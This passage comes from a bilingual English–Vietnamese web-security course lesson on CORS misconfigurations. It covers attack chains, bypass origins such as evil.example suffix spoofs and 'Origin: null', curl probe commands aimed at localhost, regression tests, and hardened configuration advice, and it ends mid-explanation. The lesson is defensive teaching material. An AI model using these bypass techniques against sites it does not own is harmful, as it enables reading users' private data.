  <li><strong>CORS + CSRF token theft chain:</strong> just traced above — proving why security layers depend on one another; broken CORS collapses CSRF token secrecy.</li>
  <li><strong>Wildcard subdomain trust (<code>*.labflow.vn</code>) + XSS or HTTP downgrade:</strong> if your API trusts every subdomain, an XSS flaw on a forgotten marketing blog (<code>blog.labflow.vn</code>, see <a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Lesson 2.1</a>) or MITM injection on an old plaintext <code>http://old.labflow.vn</code> subdomain becomes full cross-origin read access to your core API.</li>
  <li><strong>Intranet CORS without credentials (<code>ACAO: *</code>):</strong> internal dashboards reachable only inside a corporate VPN often skip cookies and rely on IP trust. Setting <code>Access-Control-Allow-Origin: *</code> lets an external website read internal endpoints through any employee's browser.</li>
  <li><strong>Cache poisoning / misrouting from missing <code>Vary: Origin</code>:</strong> when an edge cache (Cloudflare, Varnish, Nginx) caches responses without <code>Vary: Origin</code>, one origin's CORS headers leak into another origin's cached response — breaking legitimate frontends or mixing untrusted header values into shared caches.</li>
</ol>

<p><strong>How AppSec engineers detect and test CORS misconfigurations:</strong></p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1. DevTools</span><span class="lz-t">Inspect live traffic</span><span class="lz-d">Open Chrome DevTools → Network, trigger an API call, and inspect <code>Access-Control-Allow-Origin</code>, <code>Access-Control-Allow-Credentials</code>, and <code>Vary</code> on both the <code>OPTIONS</code> preflight and the main response.</span></div>
<div class="lz-step"><span class="lz-k">2. Targeted curl probes</span><span class="lz-t">Test 4 spoofed origins</span><span class="lz-d">Send <code>curl -i -H "Origin: ..."</code> with (a) <code>https://evil.example</code>, (b) <code>https://app.labflow.vn.evil.example</code>, (c) <code>null</code>, and (d) <code>http://app.labflow.vn</code>. None may appear in <code>ACAO</code>.</span></div>
<div class="lz-step"><span class="lz-k">3. Automated scanners</span><span class="lz-t">Burp Suite / OWASP ZAP</span><span class="lz-d">Proxy your staging app through Burp Suite or OWASP ZAP (covered in <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Lesson 10.2</a>); both automatically flag reflected <code>Origin</code>, <code>Origin: null</code> trust, and wildcard+credentials headers.</span></div>
<div class="lz-step"><span class="lz-k">4. SAST + CI tests</span><span class="lz-t">Semgrep + node:test</span><span class="lz-d">Block <code>origin: true</code> / <code>allowedOriginPatterns("*")</code> via Semgrep rules and run automated regression tests like Demo 4 on every pull request.</span></div>
</div>

<p>Where does CORS fit across all of Chapter 5?</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">5.1</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">CSRF &amp; SameSite</a></div><div class="lz-nsub">Stops stranger sites from forcing blind <em>writes</em> using your browser's cookies.</div></div></div>
<div class="lz-node"><span class="lz-badge">5.2</span><div class="lz-nbody"><div class="lz-ntitle">CORS misconfigurations (you are here)</div><div class="lz-nsub">Controls which cross-origin pages may <em>read</em> your API responses and issue non-simple preflighted requests.</div></div></div>
<div class="lz-node"><span class="lz-badge">5.3</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-5-3-clickjacking">Clickjacking &amp; framing</a></div><div class="lz-nsub">Stops stranger sites from hiding your real buttons inside transparent iframes (<code>X-Frame-Options</code> / <code>frame-ancestors</code>).</div></div></div>
<div class="lz-node"><span class="lz-badge">5.4</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-5-4-header">Security headers checklist</a></div><div class="lz-nsub">Locks down transport and browser defaults with <code>HSTS</code>, <code>X-Content-Type-Options: nosniff</code>, and <code>Referrer-Policy</code>.</div></div></div>
</div>

<h3>Lock it down with automated CORS regression tests</h3>
<p>A single hurried config edit during a late-night hotfix can re-introduce <code>origin: true</code> or drop <code>Vary: Origin</code>. Lock every CORS rule inside an automated <code>node:test</code> suite that runs in milliseconds on every commit (Demo 4):</p>
<pre><code class="language-javascript"><span class="tok-comment">// Run locally: node --test chay/sec-5-2-cors/04-test-hoi-quy-cors.mjs</span>
<span class="tok-comment">// Key excerpt from chay/sec-5-2-cors/04-test-hoi-quy-cors.mjs</span>
import test from <span class="tok-string">'node:test'</span>;
import assert from <span class="tok-string">'node:assert/strict'</span>;
import { createHardenedCorsApp } from <span class="tok-string">'./03-cors-chuan-production.mjs'</span>;

const app = createHardenedCorsApp();

test(<span class="tok-string">'3. Chan toan bo bypass tien to, hau to, dau cham regex va cong la'</span>, () =&gt; {
  const spoofs = [
    <span class="tok-string">'https://app.labflow.vn.evil.example'</span>,
    <span class="tok-string">'https://evil-app.labflow.vn'</span>,
    <span class="tok-string">'https://appXlabflow.vn'</span>,
    <span class="tok-string">'https://app.labflow.vn:8443'</span>,
  ];
  for (const spoof of spoofs) {
    const res = app.handleRequest({
      method: <span class="tok-string">'GET'</span>,
      path: <span class="tok-string">'/api/student/profile'</span>,
      headers: { Origin: spoof, Cookie: <span class="tok-string">'sid=sess_cuong_2026'</span> },
    });
    assert.equal(res.headers[<span class="tok-string">'access-control-allow-origin'</span>], undefined);
    assert.equal(res.headers[<span class="tok-string">'access-control-allow-credentials'</span>], undefined);
  }
});</code></pre>
<div class="out">✔ 1. Origin trong danh sach trang nhan dung ACAO, ACAC=true va Vary: Origin (0.61275ms)
✔ 2. Origin ke xau tuy y khong duoc phan chieu ACAO hay ACAC (0.634ms)
✔ 3. Chan toan bo bypass tien to, hau to, dau cham regex va cong la (0.210375ms)
✔ 4. Tu choi Origin: null (chan khai thac tu iframe sandbox) (0.121292ms)
✔ 5. Tu choi ha cap giao thuc HTTP (http://app.labflow.vn) (0.108417ms)
✔ 6. Preflight OPTIONS: 204 cho Origin tin cay, 403 va khong ACAO cho Origin la (0.097667ms)
✔ 7. Route cong khai tra ACAO: * va TUYET DOI khong bat credentials (0.068917ms)
ℹ tests 7
ℹ suites 0
ℹ pass 7
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 74.105167</div>

<h3>How teams handle CORS in production</h3>
<p>Before approving any pull request that touches Express middleware, Next.js config, Nginx, or Spring Security, senior engineers check six concrete items:</p>
<ol>
  <li><strong>Can we stay same-origin instead?</strong> If Nginx or a reverse proxy can serve both frontend and <code>/api</code> on the same origin, skip cross-origin CORS altogether.</li>
  <li><strong>Zero reflection and zero <code>null</code>:</strong> grep the diff for <code>origin: true</code>, <code>req.headers.origin</code> assigned directly to <code>Access-Control-Allow-Origin</code>, <code>allowedOriginPatterns("*")</code>, and literal <code>'null'</code>.</li>
  <li><strong>Environment-driven exact allowlist:</strong> <code>http://localhost:3000</code> may live in <code>.env.development</code>, never hardcoded into production allowlists!</li>
  <li><strong>Single ownership layer:</strong> CORS headers are emitted by EITHER the backend OR Nginx/API Gateway — never both.</li>
  <li><strong><code>Vary: Origin</code> verified:</strong> every dynamic CORS response and every <code>OPTIONS</code> response carries <code>Vary: Origin</code> so CDNs and reverse proxies never cross-contaminate cached responses.</li>
  <li><strong>CI regression tests mandatory:</strong> automated tests assert exact allowlist enforcement on every deploy.</li>
</ol>

<div class="callout ok"><strong>Assessing real impact — Cookie vs <code>Authorization: Bearer</code>:</strong> During a security triage or SWP391 code review, distinguish the authentication model before rating severity. Arbitrary <code>Origin</code> reflection + <code>Access-Control-Allow-Credentials: true</code> is immediately high-risk when endpoints authenticate via <strong>cookies</strong> (under <code>SameSite=None; Secure</code>, same-site subdomain XSS, or legacy browsers), HTTP Auth, or internal network IP (intranet). By contrast, on an API that accepts <em>only</em> an explicit <code>Authorization: Bearer</code> token kept in memory or <code>localStorage</code>, an external origin does not possess that token to attach — stealing the token typically requires <strong>XSS</strong> (<a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Lesson 2.1</a>), though teams still lock down CORS strictly (and watch out for cookie-based <code>/refresh</code> endpoints!).</div>

<table>
<thead>
<tr>
<th>Wrong / incomplete fix developers often think is enough</th>
<th>Why it fails or breaks security</th>
<th>Production-safe approach</th>
</tr>
</thead>
<tbody>
<tr>
<td><code>cors({ origin: true, credentials: true })</code> in Express</td>
<td>Reflects ANY <code>Origin</code> with credentials — completely disables SOP!</td>
<td>Use an exact <code>Set</code> allowlist callback checking <code>ALLOWED_ORIGINS.has(origin)</code>.</td>
</tr>
<tr>
<td><code>setAllowedOriginPatterns(List.of("*"))</code> + <code>allowCredentials(true)</code> in Spring Boot</td>
<td>Silently bypasses Spring's <code>*</code> guard and reflects every origin with credentials.</td>
<td>Use <code>setAllowedOrigins(List.of("https://app.labflow.vn"))</code> with exact origins from config.</td>
</tr>
<tr>
<td><code>origin.endsWith('labflow.vn')</code> or <code>startsWith('https://labflow.vn')</code></td>
<td>Bypassed by <code>https://evil-labflow.vn</code> or <code>https://labflow.vn.evil.example</code>.</td>
<td>Parse with <code>new URL()</code> at startup and compare exact <code>Set.has(origin)</code>.</td>
</tr>
<tr>
<td>Keeping <code>'null'</code> in allowlist for local testing</td>
<td>Any attacker site triggers <code>Origin: null</code> using <code>&lt;iframe sandbox&gt;</code>.</td>
<td>Never allow <code>'null'</code>; run local dev servers on <code>http://localhost:3000</code> in dev-only env.</td>
</tr>
<tr>
<td>Omitting <code>Vary: Origin</code> on dynamic CORS</td>
<td>Shared CDNs / Nginx cache one origin's <code>ACAO</code> header and serve it to another origin.</td>
<td>Always emit <code>Vary: Origin</code> (plus preflight request headers on <code>OPTIONS</code>).</td>
</tr>
<tr>
<td>Disabling CSRF because "CORS blocks other domains"</td>
<td>Simple <code>POST</code> / <code>GET</code> requests execute on the server before CORS checks the response.</td>
<td>Keep full CSRF defenses (<a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Lesson 5.1</a>) alongside strict CORS.</td>
</tr>
<tr>
<td>Setting CORS headers in both Nginx and Express</td>
<td>Produces duplicate <code>Access-Control-Allow-Origin</code> headers; browsers reject all requests.</td>
<td>Configure CORS in a single layer (usually backend) and let Nginx pass headers through cleanly.</td>
</tr>
</tbody>
</table>

<p>Quick four-command <code>curl</code> audit you can run against your own local or staging API right after deploying (illustrative commands — no <code>.out</code>; run only against your own <code>127.0.0.1</code> or staging server):</p>
<pre><code class="language-bash"><span class="tok-comment"># 1. Arbitrary Origin reflection check — response MUST NOT contain Access-Control-Allow-Origin</span>
curl -i -H <span class="tok-string">"Origin: https://evil.example"</span> http://127.0.0.1:4000/api/student/profile

<span class="tok-comment"># 2. Prefix/subdomain spoof check — MUST NOT return ACAO</span>
curl -i -H <span class="tok-string">"Origin: https://app.labflow.vn.evil.example"</span> http://127.0.0.1:4000/api/student/profile

<span class="tok-comment"># 3. Sandboxed iframe null Origin check — MUST NOT return ACAO: null</span>
curl -i -H <span class="tok-string">"Origin: null"</span> http://127.0.0.1:4000/api/student/profile

<span class="tok-comment"># 4. Preflight OPTIONS check — trusted origin gets 204 + Vary: Origin; untrusted gets 403</span>
curl -i -X OPTIONS -H <span class="tok-string">"Origin: https://evil.example"</span> -H <span class="tok-string">"Access-Control-Request-Method: DELETE"</span> http://127.0.0.1:4000/api/student/profile</code></pre>

<h3>What interviewers will ask</h3>
<ol>
  <li><strong>"Why does the browser block <code>Access-Control-Allow-Origin: *</code> when <code>credentials: 'include'</code> is set, and what mistake do developers often make when fixing it?"</strong><br>
  <em>Model answer:</em> The Fetch Standard forbids wildcard <code>*</code> with credentials so a developer cannot accidentally expose every logged-in user's private data to the entire web with one character. The classic mistake is "fixing" the error by echoing <code>req.headers.origin</code> verbatim (or setting Express <code>origin: true</code> / Spring <code>allowedOriginPatterns("*")</code>) together with <code>credentials: true</code>, which achieves the exact catastrophe the browser tried to prevent. The real fix is a strict exact-match allowlist.</li>
  <li><strong>"If our backend enforces a strict CORS allowlist, can we turn off CSRF protection?"</strong><br>
  <em>Model answer:</em> No. CORS is a browser-enforced <em>read</em> control, not a server-side <em>write</em> guard. Simple cross-origin requests (<code>GET</code>, or <code>POST</code> with <code>application/x-www-form-urlencoded</code>, <code>multipart/form-data</code>, or <code>text/plain</code>) bypass <code>OPTIONS</code> preflight and hit the server directly — carrying cookies whenever the cookie is eligible (for example <code>SameSite=None; Secure</code>, top-level <code>GET</code> under <code>SameSite=Lax</code>, or a same-site sibling subdomain). The server already executes the mutation before the browser hides the response. Cookie-authenticated endpoints always need CSRF protection (<a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Lesson 5.1</a>).</li>
  <li><strong>"Why is trusting <code>Origin: null</code> dangerous, and why must dynamic CORS responses include <code>Vary: Origin</code>?"</strong><br>
  <em>Model answer:</em> Any malicious webpage can force a browser to send <code>Origin: null</code> by running its fetch inside a sandboxed <code>&lt;iframe sandbox="allow-scripts"&gt;</code>, so trusting <code>null</code> with credentials exposes authenticated endpoints whenever cookies are sent (e.g., <code>SameSite=None; Secure</code> or older/non-Lax browsers). Meanwhile, <code>Vary: Origin</code> tells CDNs and reverse proxies to cache responses separately per calling origin, preventing one origin's <code>ACAO</code> header from being served to another.</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
<ol>
  <li>Run all four existing demos locally to inspect every header with your own eyes:<br>
  <code>node chay/sec-5-2-cors/01-cors-loi-va-khai-thac.mjs</code><br>
  <code>node chay/sec-5-2-cors/02-regex-bypass-va-preflight.mjs</code><br>
  <code>node chay/sec-5-2-cors/03-cors-chuan-production.mjs</code><br>
  <code>node --test chay/sec-5-2-cors/04-test-hoi-quy-cors.mjs</code></li>
  <li>Open <code>chay/sec-5-2-cors/03-cors-chuan-production.mjs</code> and locate the comment <code>// TODO (Bai tap Thuc hanh)</code> inside <code>createHardenedCorsApp</code> (inside the <code>if (method === 'OPTIONS')</code> block). Right now, a trusted origin sending a preflight with <code>Access-Control-Request-Method: PATCH</code> (a real HTTP method browsers send via <code>fetch()</code> that is NOT in our <code>ALLOWED_METHODS</code> allowlist — note that forbidden methods like <code>TRACE</code> or <code>CONNECT</code> are already blocked by <code>fetch()</code> before any preflight happens) still receives <code>204</code>.</li>
  <li>Implement strict preflight method validation right under that <code>// TODO</code>: read <code>const reqMethod = (h['access-control-request-method'] ?? '').toUpperCase();</code> and if <code>!ALLOWED_METHODS.has(reqMethod)</code>, return <code>{ status: 405, headers: { ...resHeaders, 'content-type': 'application/json' }, body: { error: 'CORS_METHOD_NOT_ALLOWED' } }</code> without attaching any <code>Access-Control-Allow-*</code> headers.</li>
  <li>Open <code>chay/sec-5-2-cors/04-test-hoi-quy-cors.mjs</code> and add test #8 verifying that an <code>OPTIONS</code> preflight from <code>https://app.labflow.vn</code> with <code>Access-Control-Request-Method: PATCH</code> returns status <code>405</code> and <code>res.headers['access-control-allow-origin'] === undefined</code>.</li>
</ol>
<p><strong>Done when:</strong> running <code>node --test chay/sec-5-2-cors/04-test-hoi-quy-cors.mjs</code> prints <code>tests 8</code>, <code>pass 8</code>, <code>fail 0</code>, and Demo 3 still prints status <code>204</code> for legitimate <code>DELETE</code> preflights.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Same-Origin Policy (SOP)</span><span class="v">The browser's built-in isolation rule blocking JavaScript on one origin from reading responses belonging to another origin.</span></div>
<div class="kv"><span class="k">Origin</span><span class="v">The exact three-part tuple <code>(scheme, host, port)</code> — changing any part makes two URLs cross-origin.</span></div>
<div class="kv"><span class="k">CORS (Cross-Origin Resource Sharing)</span><span class="v">HTTP response headers emitted by a server to grant controlled, opt-in exceptions to SOP for trusted origins.</span></div>
<div class="kv"><span class="k">Preflight request (OPTIONS)</span><span class="v">An automatic, credential-free <code>OPTIONS</code> probe browsers send before non-simple cross-origin requests (<code>PUT</code>/<code>DELETE</code>, JSON, custom headers).</span></div>
<div class="kv"><span class="k">Origin reflection</span><span class="v">A critical misconfiguration where a server echoes <code>req.headers.origin</code> blindly into <code>Access-Control-Allow-Origin</code> alongside <code>credentials: true</code>.</span></div>
<div class="kv"><span class="k">Origin: null</span><span class="v">Serialized opaque origin sent by sandboxed iframes, <code>file://</code> pages, and certain redirects — must never be allowlisted.</span></div>
<div class="kv"><span class="k">Vary: Origin</span><span class="v">Response header instructing CDNs, Nginx, and browser caches to key cached entries by the request's <code>Origin</code> header.</span></div>
<div class="kv"><span class="k">Access-Control-Expose-Headers</span><span class="v">Allowlist of non-safelisted response headers (such as <code>X-Request-Id</code>) that browser JavaScript is permitted to read.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li><strong>SOP</strong> is enforced by the browser (not by your server or <code>curl</code>); <strong>CORS</strong> is a controlled relaxation of SOP, never a replacement for server-side authorization or CSRF defenses.</li>
  <li>Browsers block <code>Access-Control-Allow-Origin: *</code> combined with <code>Access-Control-Allow-Credentials: true</code> — never "fix" that error by reflecting <code>req.headers.origin</code> (Express <code>origin: true</code> or Spring <code>allowedOriginPatterns("*")</code>).</li>
  <li>Hand-written <code>startsWith</code>, <code>endsWith</code>, unescaped-dot regexes, HTTP subdomains, and literal <code>Origin: null</code> are all trivially bypassable; normalize origins with <code>new URL()</code> at startup and check exact membership in a <code>Set</code>.</li>
  <li>Simple cross-origin requests (<code>GET</code>, <code>POST</code> with form/<code>text/plain</code>) skip <code>OPTIONS</code> preflight and mutate server state before CORS checks the response — always keep Lesson 5.1 CSRF defenses active.</li>
  <li>Always emit <code>Vary: Origin</code> whenever <code>ACAO</code> is chosen dynamically, separate public <code>*</code> routes (no credentials) from authenticated routes, and configure CORS in only one layer (backend OR Nginx, never both).</li>
  <li>Lock every invariant with automated <code>node:test</code> regression tests in CI so a hurried hotfix can never silently re-open cross-origin data leaks.</li>
</ul>

<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — Cross-Origin Resource Sharing (CORS)</span><span class="lc-sub">The authoritative browser reference for simple requests, OPTIONS preflights, credentials mode, and every Access-Control-* header.</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security/cors" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy — CORS</span><span class="lc-sub">Free interactive labs covering arbitrary Origin reflection, Origin: null sandbox exploits, trusted subdomain XSS chaining, and intranet CORS.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/data/definitions/942.html" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">MITRE CWE-942: Permissive Cross-domain Policy with Untrusted Domains</span><span class="lc-sub">Official weakness specification for overly broad cross-origin policies frequently cited in pentest and audit reports.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/data/definitions/346.html" target="_blank" rel="noopener">
  <span class="lc-ico">🔍</span>
  <span class="lc-body"><span class="lc-title">MITRE CWE-346: Origin Validation Error</span><span class="lc-sub">Detailed breakdown of flawed origin validation patterns (prefix/suffix/regex mistakes) and exact allowlist mitigations.</span></span>
</a>
<a class="link-card" href="https://expressjs.com/en/resources/middleware/cors.html" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">Express Official Docs — cors middleware</span><span class="lc-sub">Official documentation of dynamic origin validation callbacks, credentials, preflight caching, and why origin: true reflects all origins.</span></span>
</a>
<a class="link-card" href="https://docs.spring.io/spring-security/reference/servlet/integrations/cors.html" target="_blank" rel="noopener">
  <span class="lc-ico">🍃</span>
  <span class="lc-body"><span class="lc-title">Spring Security Reference — CORS Integration</span><span class="lc-sub">Official Spring Security 6 guide on wiring CorsConfigurationSource into SecurityFilterChain so preflight OPTIONS requests work safely.</span></span>
</a>
<a class="link-card" href="/courses/nginx" target="_blank" rel="noopener">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">Read more: Nginx Course</span><span class="lc-sub">Serve your Next.js frontend and Express API behind a single same-origin reverse proxy and avoid duplicate CORS headers in production.</span></span>
</a>
<a class="link-card" href="/courses/spring-boot" target="_blank" rel="noopener">
  <span class="lc-ico">☕</span>
  <span class="lc-body"><span class="lc-title">Read more: Spring Boot Course</span><span class="lc-sub">Master Spring Boot 3 security filter chains, environment-driven configuration, and automated MockMvc security tests.</span></span>
</a>
</div>

<div class="ml-vi">
<span class="eyebrow">Chương 5 · Bài 5.2 · CSRF, CORS và clickjacking</span>
<h2>Khi một dòng cấu hình tắt luôn tấm kính chắn của trình duyệt — SOP, CORS và những cấu hình sai</h2>
<p class="lead">Ở <a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Bài 5.1</a>, bạn đã thấy CSRF cho phép kẻ xấu kích hoạt một thao tác <em>ghi</em> mù (đổi email, huỷ lịch) mà không đọc được câu trả lời của server. Giờ hãy lật mặt kia của đồng xu: chuyện gì xảy ra nếu chỉ một dòng header trả về bất cẩn lại bảo trình duyệt mở khoá, giao toàn quyền <em>đọc</em> dữ liệu API riêng tư của bạn — email, lịch đặt phòng lab, khoá API, thậm chí cả token CSRF — cho JavaScript của kẻ lạ? Lỗ hổng đó gọi là <strong>cấu hình CORS sai (CORS misconfiguration)</strong>, mang mã điểm yếu <strong>CWE-942 (Chính sách liên miền quá lỏng với tên miền không tin cậy)</strong> cùng <strong>CWE-346 (Lỗi kiểm tra nguồn gốc Origin)</strong>, và nằm trong <strong>OWASP Top 10:2025</strong> ở mục <strong>A02:2025 Security Misconfiguration</strong> (Cấu hình bảo mật sai — trước là <strong>A05:2021 Security Misconfiguration</strong>) đi kèm <strong>A01:2025 Broken Access Control</strong> (Phân quyền hỏng — trước là <strong>A01:2021 Broken Access Control</strong>). Trong bài này, bạn sẽ học từ con số 0 về Same-Origin Policy và CORS, thấy tận mắt vì sao trình duyệt chặn <code>Origin: *</code> kèm <code>credentials</code> rồi vô tình đẩy lập trình viên rơi vào bẫy phản chiếu <code>Origin</code>, tự tay phá vỡ 4 kiểu kiểm tra regex cùng <code>Origin: null</code>, phân biệt rạch ròi CORS với CSRF, dựng cấu hình CORS chuẩn production trên Node.js/Express/Next.js/Nginx và Spring Boot 3, rồi khoá chặt mọi chốt bằng 7 test hồi quy tự động.</p>

<div class="callout warn"><strong>Luật đạo đức trước khi bắt đầu:</strong> mọi demo khai thác CORS, vượt regex và mô phỏng preflight trong bài đều chạy hoàn toàn trong tiến trình Node.js cục bộ trên máy bạn với dữ liệu LabFlow giả lập trong bộ nhớ. Tuyệt đối không dò quét hay thử nghiệm khai thác CORS trên cổng trường, web đồ án của bạn học hay bất kỳ hệ thống ngoài nào bạn không sở hữu và không có giấy phép bằng văn bản.</div>

<h3>Same-Origin Policy và CORS từ số 0 — vì sao trình duyệt chặn đọc dữ liệu khác nguồn</h3>
<p>Hãy bắt đầu bằng một hình ảnh đời thường. Tưởng tượng phòng hồ sơ sinh viên của trường (<code>api.labflow.vn</code>) được ngăn với hành lang bằng một tấm kính cường lực dày — tấm kính đó chính là <strong>Same-Origin Policy (SOP — Chính sách cùng nguồn gốc)</strong> của trình duyệt. Nhân viên ngồi ngay trong quầy cổng chính thức (<code>app.labflow.vn</code>) được quyền đọc mọi tập hồ sơ đưa ra qua cửa kính. Một người lạ đứng ngoài hành lang (<code>evil-promo.example</code>) vẫn có thể nhét một tờ đơn giấy đơn giản qua khe hòm thư (đó là lý do CSRF bằng form đơn giản ở Bài 5.1 chạy được!), nhưng tấm kính cường lực tuyệt đối không cho người lạ thò tay đọc bất kỳ tập hồ sơ phản hồi nào trả về.</p>
<p>Giờ giả sử nhà trường làm riêng một quầy giao diện web ở <code>https://app.labflow.vn</code> cần gọi đọc JSON từ máy chủ API ở <code>https://api.labflow.vn</code>. Vì hai địa chỉ này khác tên miền con, tấm kính SOP của trình duyệt mặc định chặn không cho JavaScript trên <code>app.labflow.vn</code> đọc câu trả lời từ <code>api.labflow.vn</code>. Để mở một ô cửa nhỏ có kiểm soát, máy chủ API phải dán lên phong bì phản hồi HTTP một "tờ giấy phép ngoại lệ" — chính là các header <strong>CORS (Cross-Origin Resource Sharing — Chia sẻ tài nguyên khác nguồn gốc)</strong> như <code>Access-Control-Allow-Origin</code>. Trình duyệt đọc tờ giấy phép đó: nếu giấy phép ghi đúng tên trang web đang gọi, trình duyệt mới mở ô kính và đưa nội dung JSON cho JavaScript; nếu không khớp, trình duyệt giữ chặt nội dung và báo lỗi đỏ ở bảng Console trong DevTools.</p>
<p>Sinh viên làm đồ án SWP391 hay dự án cá nhân hầu như ai cũng gặp cảnh này lúc 2 giờ sáng trước ngày demo: frontend Next.js chạy ở <code>http://localhost:3000</code>, backend Express hoặc Spring Boot chạy ở <code>http://localhost:4000</code>, vừa bấm nút gọi <code>fetch()</code> thì Chrome ném nguyên hàng chữ đỏ — <em>"Access to fetch ... has been blocked by CORS policy"</em>. Nhưng hãy tự hỏi: <strong>nếu trình duyệt KHÔNG có SOP thì sao?</strong> Khi đó, chỉ cần bạn đang đăng nhập ngân hàng, Gmail hoặc cổng sinh viên ở Tab 1 rồi lỡ mở một trang quảng cáo hay trang xem bóng đá lậu ở Tab 2, JavaScript trên Tab 2 có thể âm thầm gọi <code>fetch('https://bank.example/api/transactions', { credentials: 'include' })</code> và đọc sạch lịch sử giao dịch cùng số dư của bạn!</p>

<div class="callout ok"><strong>Mô hình tư duy cốt lõi cần thuộc lòng:</strong> CORS <strong>KHÔNG PHẢI</strong> là bức tường lửa bảo vệ server — <strong>CORS là cơ chế NỚI LỎNG CÓ KIỂM SOÁT tấm kính Same-Origin Policy của trình duyệt</strong>. Các công cụ ngoài trình duyệt như <code>curl</code>, Postman, script Python hay bot gọi server-tới-server không hề bị SOP hay CORS chặn. Khi bạn cấu hình CORS sai, không phải bạn "quên bật bảo mật" — mà bạn đang chủ động đưa cho kẻ tấn công tờ giấy phép để tắt tấm kính bảo vệ có sẵn của trình duyệt!</div>

<p>Để biết yêu cầu nào là cùng nguồn hay khác nguồn, bạn cần nắm chính xác khái niệm <strong>Origin (nguồn gốc)</strong>. Theo chuẩn HTML và URL, một Origin là bộ ba cố định <code>(scheme, host, port)</code> — tức <strong>giao thức + tên miền + cổng</strong>. Chỉ cần lệch ĐÚNG MỘT trong ba thành phần là trình duyệt coi hai trang là <strong>cross-origin (khác nguồn gốc)</strong>:</p>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">1. Scheme (giao thức)</span><span class="lz-v"><code>http://</code> và <code>https://</code> là hai nguồn gốc khác nhau dù chung một tên miền. Một trang HTTP không mã hoá KHÔNG BAO GIỜ cùng nguồn với API HTTPS.</span></div>
<div class="lz-layer"><span class="lz-k">2. Host (tên miền / subdomain)</span><span class="lz-v"><code>app.labflow.vn</code> và <code>api.labflow.vn</code> khác tên miền con nên là <strong>cross-origin</strong> — dù ở <a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Bài 5.1</a> bạn đã biết cookie coi hai tên miền này là <strong>same-site (cùng trang web)</strong>!</span></div>
<div class="lz-layer"><span class="lz-k">3. Port (cổng mạng)</span><span class="lz-v"><code>http://localhost:3000</code> và <code>http://localhost:4000</code> khác cổng nên gọi qua lại lập tức kích hoạt CORS khi chạy máy cá nhân. (Cổng mặc định 80 của HTTP và 443 của HTTPS được hiểu ngầm.)</span></div>
<div class="lz-layer"><span class="lz-k">Đường dẫn (path) KHÔNG tính</span><span class="lz-v"><code>https://app.labflow.vn/login</code> và <code>https://app.labflow.vn/api/profile</code> trùng khít cả ba thành phần nên là <strong>same-origin (cùng nguồn gốc)</strong> — không cần bất kỳ header CORS nào.</span></div>
</div>

<table>
<thead>
<tr>
<th>URL đối chiếu (so với <code>https://app.labflow.vn</code>)</th>
<th>Cùng Origin?</th>
<th>Cùng Site?</th>
<th>Giải thích</th>
</tr>
</thead>
<tbody>
<tr>
<td><code>https://app.labflow.vn/api/profile</code></td>
<td>Có</td>
<td>Có</td>
<td>Trùng hệt giao thức (<code>https</code>), tên miền (<code>app.labflow.vn</code>) và cổng ngầm định (<code>443</code>).</td>
</tr>
<tr>
<td><code>https://api.labflow.vn/profile</code></td>
<td><strong>Không</strong></td>
<td>Có</td>
<td>Khác tên miền con (<code>api</code> với <code>app</code>) nên kích hoạt CORS, dù cookie vẫn coi là cùng site.</td>
</tr>
<tr>
<td><code>http://app.labflow.vn/</code></td>
<td><strong>Không</strong></td>
<td>Không (tính giao thức)</td>
<td>Bị hạ từ <code>https</code> xuống <code>http</code>; API HTTPS tuyệt đối không được tin nguồn HTTP.</td>
</tr>
<tr>
<td><code>https://app.labflow.vn:8443/</code></td>
<td><strong>Không</strong></td>
<td>Có</td>
<td>Khác cổng (<code>8443</code> so với cổng mặc định <code>443</code>) nên là nguồn gốc khác.</td>
</tr>
<tr>
<td><code>http://localhost:3000</code> với <code>:4000</code></td>
<td><strong>Không</strong></td>
<td>Có</td>
<td>Khác cổng máy cục bộ nên cần danh sách trắng dev riêng hoặc dùng proxy.</td>
</tr>
<tr>
<td><code>https://evil-promo.example/</code></td>
<td><strong>Không</strong></td>
<td>Không</td>
<td>Khác hoàn toàn tên miền gốc — vừa khác nguồn gốc vừa khác site.</td>
</tr>
</tbody>
</table>

<p>Mỗi khi JavaScript gọi <code>fetch()</code> hoặc <code>XMLHttpRequest</code> tới một nguồn gốc khác, trình duyệt chạy đúng quy trình 4 bước sau:</p>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Trình duyệt gắn Origin</span><span class="lz-d">Trình duyệt tự động gắn header <code>Origin: https://trang-goi.example</code> vào request (JavaScript trong trình duyệt không thể sửa hay làm giả header <code>Origin</code> này).</span></div>
